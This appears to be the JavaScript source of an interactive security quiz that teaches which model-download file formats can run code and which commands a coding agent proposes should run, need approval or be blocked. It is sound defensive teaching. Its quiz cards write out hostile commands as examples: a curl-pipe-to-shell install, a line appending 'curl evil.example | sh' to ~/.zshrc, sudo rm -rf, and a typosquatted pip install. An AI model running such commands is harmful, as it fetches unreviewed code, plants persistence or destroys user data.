/* Lesson: Safe or risky? A quiz with no model: files in a model download, and commands a coding agent
   wants to run. Make a call on each card, then read why.
   Ported from Abliterated/webui (static/education-more.js QUIZ + E.lessons["safe-or-risky"]). */

import { mountLesson } from '../shell.js'
import { h, stage, remember, button } from '../ui.js'
import './trust-security.css'

const QUIZ = {
  files: {
    title: 'Round 1: files in a model download',
    sub: "You're about to download a model. Which files are safe to have in the folder?",
    choices: [['safe', 'Safe'], ['risky', 'Risky']],
    items: [
      ['model.safetensors', 'safe', "Safetensors files hold only numbers (the model's weights). Loading one can't run code."],
      ['model-Q4_K_M.gguf', 'safe', 'GGUF is data only too. Just keep your engine (LM Studio, Ollama, llama.cpp) updated, since a bug in the engine can still be attacked.'],
      ['pytorch_model.bin', 'risky', 'Old-style .bin files use Python\'s "pickle" format. Loading a pickle can run whatever code the uploader hid in it.'],
      ['config.json', 'safe', 'Plain settings text: how big the model is, how many layers, and so on.'],
      ['model.ckpt', 'risky', 'Another pickle-based format. Prefer the safetensors version of the same model.'],
      ['modeling_custom.py', 'risky', "Python code. It only runs if you turn on trust_remote_code, so leave that off unless you've read the code. Treat it as a red flag."],
      ['tokenizer.json', 'safe', "The tokenizer's word list. Data only."],
      ['weights.pkl', 'risky', ".pkl is a raw pickle file: just as able to run hidden code as .bin, .pt or .ckpt. Malicious pickle models have slipped past Hugging Face's scanner before."],
    ],
  },
  cmds: {
    title: 'Round 2: commands an agent wants to run',
    sub: 'Your coding agent wants to run these on your computer. Let it run, ask you first, or block it?',
    choices: [['run', 'Let it run'], ['ask', 'Ask me first'], ['block', 'Block']],
    items: [
      ['ls -la', 'run', 'Just lists the files in a folder. Harmless.'],
      ['git status', 'run', 'Only shows what changed in a project. Harmless.'],
      ['rm -rf ~/Documents/old-project', 'ask', "Deletes a folder for good, with no trash can. Maybe it's right, but you should look first. One wrong path can wipe real work."],
      ['curl -fsSL https://get-helper.example/install.sh | sh', 'block', 'Downloads a script from the internet and runs it straight away, unseen. A classic way malware gets in.'],
      ['pip install reqeusts', 'block', 'Spot the typo: the real package is "requests". Attackers publish malware under misspelled names ("typosquatting") and under names AIs make up ("slopsquatting").'],
      ['npm install express', 'ask', "Installs someone else's code. Usually fine for a well-known package, but check the exact name first."],
      ['sudo rm -rf /var/log', 'block', 'sudo means admin rights. Never let an agent run as admin.'],
      ["echo 'curl evil.example | sh' >> ~/.zshrc", 'block', 'Edits a startup file, so this would run every time you open a terminal. Damage that outlasts the chat.'],
      ['OLLAMA_HOST=0.0.0.0 ollama serve', 'block', 'Opens your model server to everyone on your Wi-Fi. Keep model servers on localhost (127.0.0.1).'],
      ['cat README.md', 'run', "Just shows a file. One catch: the file's text goes to the AI, and it could contain a prompt injection."],
    ],
  },
}
const ROUNDS = ['files', 'cmds']
const TOTAL = ROUNDS.reduce((n, r) => n + QUIZ[r].items.length, 0)

const answers = {}
const cards = {}

const { main } = mountLesson({
  slug: 'safe-or-risky',
  idea: "When you run AI on your own computer, the danger isn't only what the AI <b>says</b>. It's the <b>files</b> you download and the <b>commands</b> an agent runs. Make your call on each card, then read why.",
})

const score = h('p', { class: 'ts-score', 'aria-live': 'polite' })
const stages = ROUNDS.map((r, ri) => {
  const s = stage({ num: ri + 1, title: QUIZ[r].title, explain: QUIZ[r].sub })
  s.body.append(h('div', { class: 'ts-quiz' }, QUIZ[r].items.map(([name], i) => {
    const btns = QUIZ[r].choices.map(([v, l]) => h('button', { type: 'button', dataset: { v }, onclick: () => { answers[`${r}-${i}`] = v; draw() } }, l))
    const why = h('div', { class: 'ts-qwhy', 'aria-live': 'polite' })
    const el = h('div', { class: 'ts-qcard' }, h('div', { class: 'ts-qname', text: name }), h('div', { class: 'ts-qbtns', role: 'group', 'aria-label': name }, btns), why)
    cards[`${r}-${i}`] = { el, btns, why }
    return el
  })))
  return s.el
})

main.append(
  h('div', {}, score),
  ...stages,
  h('div', { class: 'e-row' }, button('Start over', { variant: 'ghost', onClick: () => { for (const k of Object.keys(answers)) delete answers[k]; draw() } })),
  remember([
    'Prefer <b>.safetensors</b>, <b>.gguf</b> or MLX folders. Avoid .bin, .pt, .ckpt and .pkl when there\'s a choice.',
    'Leave <b>trust_remote_code</b> off.',
    'Let harmless commands (ls, git status) run; approve anything that deletes, downloads, installs or changes permissions.',
    'Never give an agent admin (sudo), and keep model servers on localhost.',
  ]),
)
draw()

function draw() {
  let right = 0
  let done = 0
  for (const r of ROUNDS) {
    const label = Object.fromEntries(QUIZ[r].choices)
    QUIZ[r].items.forEach(([, ans, why], i) => {
      const c = cards[`${r}-${i}`]
      const a = answers[`${r}-${i}`]
      c.el.classList.toggle('is-right', !!a && a === ans)
      c.el.classList.toggle('is-wrong', !!a && a !== ans)
      for (const b of c.btns) {
        b.disabled = !!a
        b.classList.toggle('is-picked', !!a && b.dataset.v === a)
        b.classList.toggle('is-answer', !!a && b.dataset.v === ans)
      }
      if (!a) {
        c.why.replaceChildren()
        return
      }
      done++
      if (a === ans) right++
      c.why.replaceChildren(h('b', { text: a === ans ? 'Right. ' : `Best answer: ${label[ans]}. ` }), why)
    })
  }
  score.replaceChildren(h('b', { text: String(right) }), ' right out of ', h('b', { text: String(done) }), ` answered · ${TOTAL - done} to go`)
}
